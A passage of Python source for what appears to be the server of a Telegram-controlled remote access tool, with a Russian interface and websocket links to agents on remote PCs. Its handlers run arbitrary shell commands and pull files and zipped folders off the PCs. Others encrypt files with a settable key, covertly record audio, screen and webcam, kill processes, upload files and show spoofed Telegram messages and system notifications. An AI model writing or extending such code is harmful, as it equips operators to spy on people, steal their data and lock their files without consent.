        "encrypt": InputStates.waiting_for_encrypt,
        "decrypt": InputStates.waiting_for_decrypt,
        "change_key": InputStates.waiting_for_key,
        "kill_process": InputStates.waiting_for_process,
        "record_audio": InputStates.waiting_for_record_time,
        "record_screen": InputStates.waiting_for_record_time,
        "record_webcam": InputStates.waiting_for_record_time,
        "wallpaper": InputStates.waiting_for_wallpaper,
        "download_folder": InputStates.waiting_for_download_folder,
        "fake_telegram": InputStates.waiting_for_fake_telegram,
        "fake_notification": InputStates.waiting_for_fake_notification,
    }

    back_to = "pc"
    if input_type in ["record_audio", "record_screen", "record_webcam"]:
        back_to = "media"
    elif input_type in ["cd", "download", "mkdir", "delete", "move", "download_folder"]:
        back_to = "files"
    elif input_type in ["encrypt", "decrypt", "change_key"]:
        back_to = "files"
    elif input_type == "clipboard_set":
        back_to = "clipboard"
    elif input_type == "kill_process":
        back_to = "security"

    prompt = prompts.get(input_type, "Введите значение:")
    target_state = states_map.get(input_type, InputStates.waiting_for_message)

    await state.set_state(target_state)
    await state.update_data(back_to=back_to)
    await callback.message.answer(prompt, reply_markup=get_back_keyboard(pc_id, back_to))
    await callback.answer()

@dp.message(InputStates.waiting_for_message)
async def handle_message_input(message: Message, state: FSMContext):
    data = await state.get_data()
    pc_id = data.get("pc_id")
    result = await ws_server.send_command(pc_id, "show_message", {"text": message.text})
    await message.answer("✅ Сообщение отправлено" if not result.get("error") else f"❌ {result['error']}")
    await state.clear()

@dp.message(InputStates.waiting_for_cmd)
async def handle_cmd_input(message: Message, state: FSMContext):
    data = await state.get_data()
    pc_id = data.get("pc_id")
    result = await ws_server.send_command(pc_id, "execute_cmd", {"cmd": message.text}, timeout=60)
    output = result.get("output", result.get("error", "Нет вывода"))
    await message.answer(f"💻 <b>Вывод:</b>\n<pre>{html.escape(output[:4000])}</pre>", parse_mode="HTML")
    await state.clear()

@dp.message(InputStates.waiting_for_url)
async def handle_url_input(message: Message, state: FSMContext):
    data = await state.get_data()
    pc_id = data.get("pc_id")
    result = await ws_server.send_command(pc_id, "open_url", {"url": message.text})
    await message.answer("✅ URL открыт" if not result.get("error") else f"❌ {result['error']}")
    await state.clear()

@dp.message(InputStates.waiting_for_clipboard)
async def handle_clipboard_input(message: Message, state: FSMContext):
    data = await state.get_data()
    pc_id = data.get("pc_id")
    result = await ws_server.send_command(pc_id, "clipboard_set", {"text": message.text})
    await message.answer("✅ Буфер обмена изменён" if not result.get("error") else f"❌ {result['error']}")
    await state.clear()

@dp.message(InputStates.waiting_for_path)
async def handle_path_input(message: Message, state: FSMContext):
    data = await state.get_data()
    pc_id = data.get("pc_id")
    result = await ws_server.send_command(pc_id, "change_dir", {"path": message.text})
    if result.get("error"):
        await message.answer(f"❌ {result['error']}")
    else:
        files = result.get("files", "")
        path = result.get("path", message.text)
        await message.answer(f"📂 <b>{path}</b>\n<pre>{files[:4000]}</pre>",
                            parse_mode="HTML", reply_markup=get_back_keyboard(pc_id, "files"))
    await state.clear()

@dp.message(InputStates.waiting_for_download)
async def handle_download_input(message: Message, state: FSMContext):
    data = await state.get_data()
    pc_id = data.get("pc_id")
    await message.answer("⏳ Скачивание файла...")
    result = await ws_server.send_command(pc_id, "download_file", {"path": message.text}, timeout=120)
    if result.get("error"):
        await message.answer(f"❌ {result['error']}")
    elif result.get("data"):
        file_data = base64.b64decode(result["data"])
        filename = result.get("filename", "file")
        file = BufferedInputFile(file_data, filename=filename)
        await message.answer_document(file, reply_markup=get_back_keyboard(pc_id, "files"))
    await state.clear()

@dp.message(InputStates.waiting_for_mkdir)
async def handle_mkdir_input(message: Message, state: FSMContext):
    data = await state.get_data()
    pc_id = data.get("pc_id")
    result = await ws_server.send_command(pc_id, "create_folder", {"name": message.text})
    await message.answer("✅ Папка создана" if not result.get("error") else f"❌ {result['error']}",
                        reply_markup=get_back_keyboard(pc_id, "files"))
    await state.clear()

@dp.message(InputStates.waiting_for_delete)
async def handle_delete_input(message: Message, state: FSMContext):
    data = await state.get_data()
    pc_id = data.get("pc_id")
    result = await ws_server.send_command(pc_id, "delete", {"path": message.text})
    await message.answer("✅ Удалено" if not result.get("error") else f"❌ {result['error']}",
                        reply_markup=get_back_keyboard(pc_id, "files"))
    await state.clear()

@dp.message(InputStates.waiting_for_move)
async def handle_move_input(message: Message, state: FSMContext):
    data = await state.get_data()
    pc_id = data.get("pc_id")
    try:
        src, dst = message.text.split("->")
        result = await ws_server.send_command(pc_id, "move", {"src": src.strip(), "dst": dst.strip()})
        await message.answer("✅ Перемещено" if not result.get("error") else f"❌ {result['error']}",
                            reply_markup=get_back_keyboard(pc_id, "files"))
    except:
        await message.answer("❌ Неверный формат. Используйте: путь1 -> путь2")
    await state.clear()

@dp.message(InputStates.waiting_for_encrypt)
async def handle_encrypt_input(message: Message, state: FSMContext):
    data = await state.get_data()
    pc_id = data.get("pc_id")
    result = await ws_server.send_command(pc_id, "encrypt", {"path": message.text})
    await message.answer("✅ Зашифровано" if not result.get("error") else f"❌ {result['error']}",
                        reply_markup=get_back_keyboard(pc_id, "files"))
    await state.clear()

@dp.message(InputStates.waiting_for_decrypt)
async def handle_decrypt_input(message: Message, state: FSMContext):
    data = await state.get_data()
    pc_id = data.get("pc_id")
    result = await ws_server.send_command(pc_id, "decrypt", {"path": message.text})
    await message.answer("✅ Расшифровано" if not result.get("error") else f"❌ {result['error']}",
                        reply_markup=get_back_keyboard(pc_id, "files"))
    await state.clear()

@dp.message(InputStates.waiting_for_key)
async def handle_key_input(message: Message, state: FSMContext):
    data = await state.get_data()
    pc_id = data.get("pc_id")
    result = await ws_server.send_command(pc_id, "change_encryption_key", {"key": message.text})
    await message.answer("✅ Ключ изменён" if not result.get("error") else f"❌ {result['error']}",
                        reply_markup=get_back_keyboard(pc_id, "files"))
    await state.clear()

@dp.message(InputStates.waiting_for_process)
async def handle_process_input(message: Message, state: FSMContext):
    data = await state.get_data()
    pc_id = data.get("pc_id")
    result = await ws_server.send_command(pc_id, "kill_process", {"process": message.text})
    await message.answer("✅ Процесс завершён" if not result.get("error") else f"❌ {result['error']}",
                        reply_markup=get_back_keyboard(pc_id, "security"))
    await state.clear()

@dp.message(InputStates.waiting_for_record_time)
async def handle_record_time_input(message: Message, state: FSMContext):
    data = await state.get_data()
    pc_id = data.get("pc_id")
    input_type = data.get("input_type")
    chat_id = message.chat.id

    try:
        duration = int(message.text)
    except:
        await message.answer("❌ Введите число секунд")
        return

    command_map = {
        "record_audio": "record_audio",
        "record_screen": "record_screen",
        "record_webcam": "record_webcam",
    }

    command = command_map.get(input_type, "record_audio")

    active_recordings[chat_id] = pc_id

    status_msg = await message.answer(f"⏳ Запись {duration} сек...\n\nИспользуйте /stop для остановки",
                                       reply_markup=get_stop_recording_keyboard(pc_id))

    result = await ws_server.send_command(pc_id, command, {"duration": duration}, timeout=duration + 60)

    active_recordings.pop(chat_id, None)

    if result.get("error"):
        await message.answer(f"❌ {result['error']}")
    elif result.get("data"):
        file_data = base64.b64decode(result["data"])
        ext = "mp3" if input_type == "record_audio" else "mp4"
        file = BufferedInputFile(file_data, filename=f"recording.{ext}")
        if input_type == "record_audio":
            await message.answer_audio(file, reply_markup=get_back_keyboard(pc_id, "media"))
        else:
            await message.answer_video(file, reply_markup=get_back_keyboard(pc_id, "media"))
    await state.clear()

@dp.message(InputStates.waiting_for_download_folder)
async def handle_download_folder_input(message: Message, state: FSMContext):
    data = await state.get_data()
    pc_id = data.get("pc_id")
    await message.answer("⏳ Архивирование папки...")
    result = await ws_server.send_command(pc_id, "download_folder", {"path": message.text}, timeout=300)
    if result.get("error"):
        await message.answer(f"❌ {result['error']}")
    elif result.get("data"):
        file_data = base64.b64decode(result["data"])
        file = BufferedInputFile(file_data, filename="folder.zip")
        await message.answer_document(file, reply_markup=get_back_keyboard(pc_id, "files"))
    await state.clear()

@dp.message(InputStates.waiting_for_fake_telegram)
async def handle_fake_telegram_input(message: Message, state: FSMContext):
    data = await state.get_data()
    pc_id = data.get("pc_id")

    lines = message.text.strip().split('\n')
    if len(lines) < 2:
        await message.answer("❌ Введите имя и сообщение на разных строках")
        return

    sender = lines[0].strip()
    msg_text = lines[1].strip()
    color = lines[2].strip() if len(lines) > 2 else "#0088cc"

    try:
        await message.delete()
    except:
        pass

    result = await ws_server.send_command(pc_id, "fake_telegram", {"sender": sender, "message": msg_text, "color": color})

    status = "✅ Фейк Telegram отправлен" if not result.get("error") else f"❌ {result.get('error')}"
    await message.answer(status, reply_markup=get_back_keyboard(pc_id, "fun"))
    await state.clear()

@dp.message(InputStates.waiting_for_fake_notification)
async def handle_fake_notification_input(message: Message, state: FSMContext):
    data = await state.get_data()
    pc_id = data.get("pc_id")

    lines = message.text.strip().split('\n')
    if len(lines) < 3:
        await message.answer("❌ Введите приложение, заголовок и текст на разных строках")
        return

    app_name = lines[0].strip()
    title = lines[1].strip()
    text = lines[2].strip()
    color = lines[3].strip() if len(lines) > 3 else "#4a90d9"

    try:
        await message.delete()
    except:
        pass

    result = await ws_server.send_command(pc_id, "fake_notification", {"app": app_name, "title": title, "message": text, "color": color})

    status = "✅ Уведомление отправлено" if not result.get("error") else f"❌ {result.get('error')}"
    await message.answer(status, reply_markup=get_back_keyboard(pc_id, "fun"))
    await state.clear()

@dp.callback_query(F.data.startswith("rename:"))
async def rename_pc_request(callback: CallbackQuery, state: FSMContext):
    pc_id = callback.data.split(":")[1]
    await state.update_data(pc_id=pc_id)
    await state.set_state(InputStates.waiting_for_rename)
    await callback.message.answer("✏️ Введите новое имя для ПК:")
    await callback.answer()

@dp.message(InputStates.waiting_for_rename)
async def handle_rename_input(message: Message, state: FSMContext):
    data = await state.get_data()
    pc_id = data.get("pc_id")
    await db.rename_pc(pc_id, message.text)
    await message.answer(f"✅ ПК переименован в: {message.text}")
    await state.clear()

@dp.callback_query(F.data.startswith("confirm:"))
async def confirm_action(callback: CallbackQuery):
    parts = callback.data.split(":")
    action = parts[1]
    pc_id = parts[2]
    try:
        await callback.message.edit_text(
            f"⚠️ Вы уверены, что хотите выполнить: <b>{action}</b>?",
            reply_markup=get_confirm_keyboard(action, pc_id),
            parse_mode="HTML"
        )
    except TelegramBadRequest:
        pass
    await callback.answer()

@dp.callback_query(F.data.startswith("confirmed:"))
async def execute_confirmed(callback: CallbackQuery):
    parts = callback.data.split(":")
    action = parts[1]
    pc_id = parts[2]

    await db.add_log(callback.from_user.id, pc_id, action)
    result = await ws_server.send_command(pc_id, action)
    try:
        await callback.message.edit_text(
            f"✅ Команда {action} выполнена" if not result.get("error") else f"❌ {result['error']}",
            reply_markup=get_back_keyboard(pc_id)
        )
    except TelegramBadRequest:
        pass
    await callback.answer()

@dp.callback_query(F.data.startswith("upload:"))
async def upload_request(callback: CallbackQuery, state: FSMContext):
    pc_id = callback.data.split(":")[1]
    await state.update_data(pc_id=pc_id)
    await state.set_state(InputStates.waiting_for_upload)
    await callback.message.answer("📤 Отправьте файл для загрузки на ПК:",
                                   reply_markup=get_back_keyboard(pc_id, "files"))
    await callback.answer()

@dp.message(InputStates.waiting_for_upload, F.document)
async def handle_upload(message: Message, state: FSMContext):
    data = await state.get_data()
    pc_id = data.get("pc_id")
    file = await bot.get_file(message.document.file_id)
    file_data = await bot.download_file(file.file_path)
    encoded = base64.b64encode(file_data.read()).decode()
    result = await ws_server.send_command(pc_id, "upload_file",
                                          {"filename": message.document.file_name, "data": encoded}, timeout=120)
    await message.answer("✅ Файл загружен" if not result.get("error") else f"❌ {result['error']}",
                        reply_markup=get_back_keyboard(pc_id, "files"))
    await state.clear()

@dp.callback_query(F.data == "admin:panel")
async def admin_panel(callback: CallbackQuery):
    if not await check_admin(callback.from_user.id):
        await callback.answer("⛔ Доступ запрещен", show_alert=True)
        return
    try:
        await callback.message.edit_text("🔧 <b>Админ панель</b>",
                                         reply_markup=get_admin_keyboard(), parse_mode="HTML")
    except TelegramBadRequest:
        pass
    await callback.answer()

@dp.callback_query(F.data == "admin:logs")
async def admin_logs(callback: CallbackQuery):
    logs = await db.get_logs(50)
    if not logs:
        await callback.message.answer("📜 Логи пусты")
    else:
        logs_text = "\n".join([f"[{log.get('timestamp', '')}] User {log.get('user_id', '')} -> PC {log.get('pc_id', '')}: {log.get('action', '')}" for log in logs])
        file = BufferedInputFile(logs_text.encode(), filename="logs.txt")
        await callback.message.answer_document(file, caption="📜 Логи действий")
    await callback.answer()

@dp.callback_query(F.data == "admin:users")
async def admin_users(callback: CallbackQuery):
    users = await db.get_all_users()
    if not users:
        await callback.message.answer("👥 Пользователи не найдены")
    else:
        text = "<b>👥 Пользователи:</b>\n\n"
        for user in users:
            text += f"ID: <code>{user.get('user_id', '')}</code>\nUsername: @{user.get('username') or 'N/A'}\n"
            text += f"Имя: {user.get('first_name', '')} {user.get('last_name') or ''}\nРегистрация: {user.get('registered_at', '')}\n─────────────\n"
        await callback.message.answer(text[:4000], parse_mode="HTML")
    await callback.answer()

@dp.callback_query(F.data == "admin:add_admin")
async def admin_add_admin(callback: CallbackQuery, state: FSMContext):
    await state.set_state(InputStates.waiting_for_admin_id)
    await callback.message.answer("➕ Введите Telegram ID нового админа:")
    await callback.answer()

@dp.message(InputStates.waiting_for_admin_id)
async def handle_add_admin(message: Message, state: FSMContext):
    try:
        new_admin_id = int(message.text)
        await db.add_admin(new_admin_id, "", message.from_user.id)
        await message.answer(f"✅ Админ {new_admin_id} добавлен")
    except:
        await message.answer("❌ Неверный ID")
    await state.clear()

@dp.callback_query(F.data == "admin:remove_admin")
async def admin_remove_admin(callback: CallbackQuery, state: FSMContext):
    await state.set_state(InputStates.waiting_for_remove_admin)
    await callback.message.answer("➖ Введите Telegram ID админа для удаления:")
    await callback.answer()

@dp.message(InputStates.waiting_for_remove_admin)
async def handle_remove_admin(message: Message, state: FSMContext):
    try:
        admin_id = int(message.text)
        await db.remove_admin(admin_id)
        await message.answer(f"✅ Админ {admin_id} удалён")
    except:
        await message.answer("❌ Неверный ID")
    await state.clear()

@dp.callback_query(F.data == "admin:list_admins")
async def admin_list_admins(callback: CallbackQuery):
    admins = await db.get_all_admins()
    if not admins:
        text = "👑 Список админов пуст"
    else:
        text = "<b>👑 Админы:</b>\n\n"
        for admin in admins:
            text += f"ID: <code>{admin.get('user_id', '')}</code>\nUsername: @{admin.get('username') or 'N/A'}\nДобавлен: {admin.get('added_at', '')}\n─────────────\n"
    await callback.message.answer(text, parse_mode="HTML")
    await callback.answer()

@dp.callback_query(F.data == "admin:db_menu")
async def admin_db_menu(callback: CallbackQuery):
    try:
        await callback.message.edit_text("💾 <b>Управление базой данных</b>",
                                         reply_markup=get_db_menu_keyboard(), parse_mode="HTML")
    except TelegramBadRequest:
        pass
    await callback.answer()

@dp.callback_query(F.data == "admin:db_download")
async def admin_db_download(callback: CallbackQuery):
    data = await db.export_db()
    file = BufferedInputFile(data, filename="database_export.json")
    await callback.message.answer_document(file, caption="💾 Экспорт базы данных (JSON)")
    await callback.answer()

@dp.callback_query(F.data == "admin:db_recreate")
async def admin_db_recreate(callback: CallbackQuery):
    await db.init_db()
    await db.clear_cache()
    await callback.message.answer("✅ Таблицы пересозданы, кэш очищен")
    await callback.answer()

@dp.callback_query(F.data == "admin:db_delete")
async def admin_db_delete(callback: CallbackQuery):
    await db.clear_cache()
    await callback.message.answer("✅ Кэш очищен")
    await callback.answer()

@dp.callback_query(F.data.startswith("updates:"))
async def updates_menu(callback: CallbackQuery):
    pc_id = callback.data.split(":")[1]
    if not await check_admin(callback.from_user.id):
        await callback.answer("⛔ Доступ запрещен", show_alert=True)
        return
    
    from updater import update_manager
    pc = await db.get_pc(pc_id)
    current_version = pc.get('current_version', 'unknown') if pc else 'unknown'
    update_info = await update_manager.check_for_updates(pc_id, current_version)
    
    text = f"🔄 <b>Обновления для {pc.get('name', pc_id) if pc else pc_id}</b>\n\n"
    text += f"📌 Текущая версия: <code>{pc.get('current_version', 'unknown') if pc else 'unknown'}</code>\n"
    
    pending_updates = update_info if isinstance(update_info, list) else []
    
    if pending_updates:
        text += f"✅ Доступно обновлений: {len(pending_updates)}\n\n"
        for upd in pending_updates[:5]:
            text += f"• <code>{upd.get('version')}</code>"
            if upd.get('is_testing'):
                text += " 🧪 (тест)"
            text += "\n"
    else:
        text += "✅ Обновлений нет"
    
    try:
        await callback.message.edit_text(text, reply_markup=get_updates_keyboard(pc_id), parse_mode="HTML")
    except TelegramBadRequest:
        pass
    await callback.answer()

@dp.callback_query(F.data.startswith("modules:"))
async def modules_menu(callback: CallbackQuery):
    pc_id = callback.data.split(":")[1]
    if not await check_admin(callback.from_user.id):
        await callback.answer("⛔ Доступ запрещен", show_alert=True)
        return
    
    modules = await db.get_pc_modules(pc_id)
    pc = await db.get_pc(pc_id)
    
    text = f"📦 <b>Модули для {pc.get('name', pc_id) if pc else pc_id}</b>\n\n"
    
    if modules:
        for mod in modules:
            status = "✅" if mod.get('is_installed') else "❌"
            text += f"{status} <b>{mod.get('module_name')}</b>\n"
            if mod.get('installed_version'):
                text += f"   Версия: {mod.get('installed_version')}\n"
            text += "\n"
    else:
        text += "📭 Модули не установлены"
    
    try:
        await callback.message.edit_text(text, reply_markup=get_modules_keyboard(pc_id), parse_mode="HTML")
    except TelegramBadRequest:
        pass
    await callback.answer()

@dp.callback_query(F.data.startswith("check_updates:"))
async def check_updates_action(callback: CallbackQuery):
    pc_id = callback.data.split(":")[1]
    if not await check_admin(callback.from_user.id):
        await callback.answer("⛔ Доступ запрещен", show_alert=True)
        return
    
    if not ws_server.is_online(pc_id):
        await callback.answer("❌ ПК оффлайн", show_alert=True)
        return
    
    await callback.answer("⏳ Проверка обновлений...")
    result = await ws_server.send_command(pc_id, "check_updates", {}, timeout=10)
    
    if result.get("error"):
        await callback.message.answer(f"❌ {result['error']}")
    else:
        await callback.message.answer(f"✅ Проверка завершена: {result.get('status', 'OK')}")

@dp.callback_query(F.data.startswith("install_update:"))
async def install_update_action(callback: CallbackQuery):
    pc_id = callback.data.split(":")[1]
    if not await check_admin(callback.from_user.id):
        await callback.answer("⛔ Доступ запрещен", show_alert=True)
        return
    
    # from .updater import VersionManager, UpdateInstaller
    
    pc = await db.get_pc(pc_id)
    current_version = pc.get('current_version', '1.0.0') if pc else '1.0.0'
    
    update_info = await update_manager.check_for_updates(pc_id, current_version)
    if not update_info:
        await callback.answer("❌ Нет доступных обновлений", show_alert=True)
        return
    
    # Get first available update
    update = update_info[0]
    
    await callback.answer("⏳ Установка обновления...")
    
    # Send update command to agent
    cmd_result = await ws_server.send_command(pc_id, "update", {
        "url": update['file_path'], 
        "version": update['version'],
        "hash": update.get('file_hash', '')
    })
    
    if cmd_result and cmd_result.get("error"):
         result = {"error": cmd_result["error"]}
    else:
         # Update DB record
         await update_manager.install_update(pc_id, update['version'], "client", update['file_path'])
         result = {"status": "Команда обновления отправлена"}

    if result.get("error"):
        await callback.message.answer(f"❌ {result['error']}")
    else:
        await callback.message.answer(f"✅ {result.get('status', 'Обновление установлено')}")

@dp.callback_query(F.data.startswith("toggle_test_pc:"))
async def toggle_test_pc(callback: CallbackQuery):
    pc_id = callback.data.split(":")[1]
    if not await check_admin(callback.from_user.id):
        await callback.answer("⛔ Доступ запрещен", show_alert=True)
        return
    
    pc = await db.get_pc(pc_id)
    if not pc:
        await callback.answer("❌ ПК не найден", show_alert=True)
        return
    
    is_test = not pc.get('is_test_pc', False)
    await db.set_test_pc(pc_id, is_test)
    
    status = "включен" if is_test else "выключен"
    await callback.answer(f"✅ Тестовый режим {status}")
    
    # Refresh menu
    from .updater import VersionManager
    update_info = await VersionManager.check_for_updates(pc_id)
    text = f"🔄 <b>Обновления для {pc.get('name', pc_id)}</b>\n\n"
    text += f"📌 Текущая версия: <code>{pc.get('current_version', 'unknown')}</code>\n"
    if update_info.get("has_updates"):
        text += f"✅ Доступно обновлений: {len(update_info.get('pending_updates', []))}\n"
    else:
        text += "✅ Обновлений нет"
    try:
        await callback.message.edit_text(text, reply_markup=get_updates_keyboard(pc_id), parse_mode="HTML")
    except TelegramBadRequest:
        pass

@dp.callback_query(F.data == "admin:updates_menu")
async def admin_updates_menu(callback: CallbackQuery):
    if not await check_admin(callback.from_user.id):
        await callback.answer("⛔ Доступ запрещен", show_alert=True)
        return
    
    try:
        await callback.message.edit_text("🔄 <b>Управление обновлениями</b>",
                                         reply_markup=get_admin_updates_keyboard(), parse_mode="HTML")
    except TelegramBadRequest:
        pass
    await callback.answer()

@dp.callback_query(F.data == "admin:modules_menu")
async def admin_modules_menu(callback: CallbackQuery):
    if not await check_admin(callback.from_user.id):
        await callback.answer("⛔ Доступ запрещен", show_alert=True)
        return
    
    try:
        await callback.message.edit_text("📦 <b>Управление модулями</b>",
                                         reply_markup=get_admin_modules_keyboard(), parse_mode="HTML")
    except TelegramBadRequest:
        pass
    await callback.answer()

@dp.callback_query(F.data == "settings")
async def settings_menu(callback: CallbackQuery):
    if not await check_admin(callback.from_user.id):
        await callback.answer("⛔ Доступ запрещен", show_alert=True)
        return
    try:
        await callback.message.edit_text("⚙️ <b>Настройки</b>",
                                         reply_markup=get_settings_keyboard(), parse_mode="HTML")
    except TelegramBadRequest:
        pass
    await callback.answer()

@dp.callback_query(F.data == "settings:dashboard_users")
async def dashboard_users_menu(callback: CallbackQuery):
    if not await check_admin(callback.from_user.id):
        return
    
    users = await db.get_all_dashboard_users()
    try:
        await callback.message.edit_text("👥 <b>Пользователи панели</b>",
                                         reply_markup=get_dashboard_users_keyboard(users), parse_mode="HTML")
    except TelegramBadRequest:
        pass
    await callback.answer()

@dp.callback_query(F.data == "dash_user:add")
async def add_dash_user_start(callback: CallbackQuery, state: FSMContext):
    await state.set_state(InputStates.waiting_for_dashboard_username)
    await callback.message.answer("➕ Введите имя пользователя для панели:")
    await callback.answer()

@dp.message(InputStates.waiting_for_dashboard_username)
async def handle_dash_username(message: Message, state: FSMContext):
    username = message.text.strip()
    existing = await db.get_dashboard_user_by_username(username)
    if existing:
        await message.answer("❌ Пользователь с таким именем уже существует.")
        return
    
    await state.update_data(username=username)
    await state.set_state(InputStates.waiting_for_dashboard_password)
    await message.answer("🔑 Введите пароль:")

@dp.message(InputStates.waiting_for_dashboard_password)
async def handle_dash_password(message: Message, state: FSMContext):
    password = message.text.strip()
    data = await state.get_data()
    username = data.get("username")
    
    # Generate 32-byte hex key (256 bits)
    auth_key = secrets.token_hex(32)
    
    # In a real scenario we might hash the password, but here the requirement is:
    # "at entry requests login/password, encrypts them with key"
    # So the dashboard needs the raw password? Or does the user enter raw password and client encrypts it?
    # Requirement: "creates users and stores in DB... gives user pass and crypto key... client writes login pass key... encrypts login and pass with key"
    # So we store the password? Or a hash? 
    # If client sends encrypted(password), server decrypts with key, gets password, compares with DB.
    # So DB should store something to compare against. Preferably hash.
    # But if we encrypt "login+password", on server we get "login+password".
    # We can match login, then verify password. 
    # Let's store password hash for security, but for now to keep it simple as requested ("stores in DB"), 
    # I will stick to storing it as is or hash it. Hashing is better.
    # But the client sends encrypted password. If I store hash, I decrypt -> hash -> compare.
    # OK, I will store hash. But wait, "gives user pass and crypto key".
    
    import hashlib
    pass_hash = hashlib.sha256(password.encode()).hexdigest()
    
    await db.add_dashboard_user(username, pass_hash, auth_key, message.from_user.id)
    
    await message.answer(
        f"✅ Пользователь создан!\n\n"
        f"👤 Логин: <code>{username}</code>\n"
        f"🔑 Пароль: <code>{password}</code>\n"
        f"🔐 Ключ шифрования: <code>{auth_key}</code>\n\n"
        f"⚠️ Сохраните ключ! Он нужен для входа.",
        parse_mode="HTML"
    )
    await state.clear()
    
    # Refresh menu if possible? No, difficult from message handler.

@dp.callback_query(F.data.startswith("dash_user:"))
async def dash_user_details(callback: CallbackQuery):
    action = callback.data.split(":")[1]
    
    if action == "add":
        return # Handled above
    if action == "remove":
        # Show list to remove?
        # Actually my keyboard has a list. If I click a user it sends dash_user:<username>
        # So "remove" button in the keyboard is redundant if I can click users to delete them?
        # No, "remove" button was intended to switch mode or something.
        # Let's make "remove" just prompt "Click on a user to delete" but that's complex UI.
        # Let's handle generic user click as showing details with Delete button.
        pass

    username = action
    user = await db.get_dashboard_user_by_username(username)
    
    if not user:
        await callback.answer("❌ Пользователь не найден", show_alert=True)
        # Refresh list
        users = await db.get_all_dashboard_users()
        try:
            await callback.message.edit_reply_markup(reply_markup=get_dashboard_users_keyboard(users))
        except:
            pass
        return

    text = f"👤 <b>Пользователь: {user['username']}</b>\n\n"
    text += f"🔐 Ключ: <code>{user['auth_key']}</code>\n"
    text += f"📅 Создан: {user['created_at']}"
    
    builder = InlineKeyboardBuilder()
    builder.row(InlineKeyboardButton(text="🗑 Удалить", callback_data=f"dash_del:{username}"))
    builder.row(InlineKeyboardButton(text="⬅️ Назад", callback_data="settings:dashboard_users"))
    
    try:
        await callback.message.edit_text(text, reply_markup=builder.as_markup(), parse_mode="HTML")
    except TelegramBadRequest:
        pass
    await callback.answer()

@dp.callback_query(F.data.startswith("dash_del:"))
async def delete_dash_user(callback: CallbackQuery):
    username = callback.data.split(":")[1]
    await db.delete_dashboard_user(username)
    
    await callback.answer(f"✅ Пользователь {username} удален")
    
    # Back to list
    users = await db.get_all_dashboard_users()
    try:
        await callback.message.edit_text("👥 <b>Пользователи панели</b>",
                                         reply_markup=get_dashboard_users_keyboard(users), parse_mode="HTML")
    except TelegramBadRequest:
        pass

async def run_ws_server():
    await ws_server.start()

async def run_bot():
    print("[*] Bot starting...")
    await dp.start_polling(bot)

async def main():
    await db.init_db()
    if FIRST_ADMIN_ID:
        await db.add_admin(FIRST_ADMIN_ID, "first_admin", None)
    
    # Sync version file with database
    await VersionManager.sync_version_from_db()
    
    await asyncio.gather(run_ws_server(), run_bot())

if __name__ == "__main__":
    print("""
                                d8b           
                      d8P   88P           
                   d888888Pd88            
  88bd88b d888b8b    ?88'  888  ?88   d8P 
  88P'  `d8P' ?88    88P   ?88  d88   88  
 d88     88b  ,88b   88b    88b ?8(  d88  
d88'     `?88P'`88b  `?8b    88b`?88P'?8b 
                                       )88
    Starting Server...                ,d8P
                                   `?888P'

    """)
    asyncio.run(main())
